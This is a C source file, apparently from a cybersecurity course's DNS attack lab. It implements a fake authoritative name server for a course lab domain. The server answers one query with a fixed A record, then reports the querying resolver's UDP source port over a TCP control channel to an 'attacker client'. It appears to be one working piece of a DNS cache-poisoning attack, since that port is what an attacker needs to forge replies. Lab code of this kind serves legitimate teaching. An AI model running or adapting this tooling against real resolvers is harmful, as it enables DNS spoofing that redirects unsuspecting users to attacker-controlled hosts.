#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/in.h>

#include <ldns/ldns.h>

#define DNS_PORT   53
#define CTRL_PORT  5555   // tcp channel to attacker client

// simple udp socket on port 53 for our fake auth ns
static int make_dns_socket(void) {
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) {
        exit(1);
    }

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family      = AF_INET;
    addr.sin_port        = htons(DNS_PORT);
    addr.sin_addr.s_addr = htonl(INADDR_ANY);

    if (bind(s, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        close(s);
        exit(1);
    }
    return s;
}

// tcp listener for the control connection
static int make_ctrl_listener(void) {
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) {
        exit(1);
    }

    int opt = 1;
    if (setsockopt(s, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt)) < 0) {
        close(s);
        exit(1);
    }
    opt = 1;
    if (setsockopt(s, SOL_SOCKET, SO_REUSEPORT, &opt, sizeof(opt)) < 0) {
        close(s);
        exit(1);
    }

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family      = AF_INET;
    addr.sin_port        = htons(CTRL_PORT);
    addr.sin_addr.s_addr = htonl(INADDR_ANY);

    if (bind(s, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        close(s);
        exit(1);
    }
    if (listen(s, 1) < 0) {
        close(s);
        exit(1);
    }

    return s;
}

// build a plain A answer for www.attacker.cybercourse.example.com
static ldns_pkt *make_attacker_reply(ldns_pkt *query) {
    ldns_pkt *resp = ldns_pkt_new();
    if (!resp) {
        return NULL;
    }

    ldns_pkt_set_id(resp, ldns_pkt_id(query));
    ldns_pkt_set_qr(resp, 1);
    ldns_pkt_set_aa(resp, 1);
    ldns_pkt_set_rd(resp, ldns_pkt_rd(query));
    ldns_pkt_set_ra(resp, 0);

    ldns_rr_list *q_list = ldns_pkt_question(query);
    if (q_list != NULL && ldns_rr_list_rr_count(q_list) > 0) {
        ldns_rr *q = ldns_rr_clone(ldns_rr_list_rr(q_list, 0));
        if (q != NULL) {
            ldns_pkt_push_rr(resp, LDNS_SECTION_QUESTION, q);
        }
    }
    ldns_rr *ans = NULL;
    ldns_status st = ldns_rr_new_frm_str(
        &ans,
        "www.attacker.cybercourse.example.com. 60 IN A 192.168.1.201",
        0,
        NULL,
        NULL
    );
    if (st == LDNS_STATUS_OK && ans != NULL) {
        ldns_pkt_push_rr(resp, LDNS_SECTION_ANSWER, ans);
    } else if (ans != NULL) {
        ldns_rr_free(ans);
    }

    return resp;
}

int main(void) {
    int dns_sock    = make_dns_socket();
    int listen_sock = make_ctrl_listener();

    struct sockaddr_in cli_addr;
    socklen_t cli_len = sizeof(cli_addr);
    int ctrl_sock = accept(listen_sock, (struct sockaddr *)&cli_addr, &cli_len);
    if (ctrl_sock < 0) {
        close(dns_sock);
        close(listen_sock);
        exit(1);
    }

    unsigned char buf[1500];
    struct sockaddr_in resolver_addr;
    socklen_t resolver_len = sizeof(resolver_addr);

    ssize_t n = recvfrom(dns_sock,
                         buf,
                         sizeof(buf),
                         0,
                         (struct sockaddr *)&resolver_addr,
                         &resolver_len);
    if (n < 0) {
        close(dns_sock);
        close(ctrl_sock);
        close(listen_sock);
        exit(1);
    }

    uint16_t resolver_port = ntohs(resolver_addr.sin_port);

    ldns_pkt *query = NULL;
    ldns_status st = ldns_wire2pkt(&query, buf, (size_t)n);
    if (st != LDNS_STATUS_OK || query == NULL) {
        close(dns_sock);
        close(ctrl_sock);
        close(listen_sock);
        exit(1);
    }

    ldns_pkt *response = make_attacker_reply(query);
    if (!response) {
        ldns_pkt_free(query);
        close(dns_sock);
        close(ctrl_sock);
        close(listen_sock);
        exit(1);
    }

    uint8_t *wire = NULL;
    size_t wire_len = 0;
    st = ldns_pkt2wire(&wire, response, &wire_len);
    if (st == LDNS_STATUS_OK && wire != NULL && wire_len > 0U) {
        (void)sendto(dns_sock,
                     wire,
                     wire_len,
                     0,
                     (struct sockaddr *)&resolver_addr,
                     resolver_len);
        free(wire);
    }

    ldns_pkt_free(query);
    ldns_pkt_free(response);

    char port_buf[16];
    int written = snprintf(port_buf, sizeof(port_buf), "%u\n",
                           (unsigned int)resolver_port);
    if (written > 0) {
        (void)send(ctrl_sock, port_buf, (size_t)written, 0);
    }

    close(dns_sock);
    close(ctrl_sock);
    close(listen_sock);
    return 0;
}

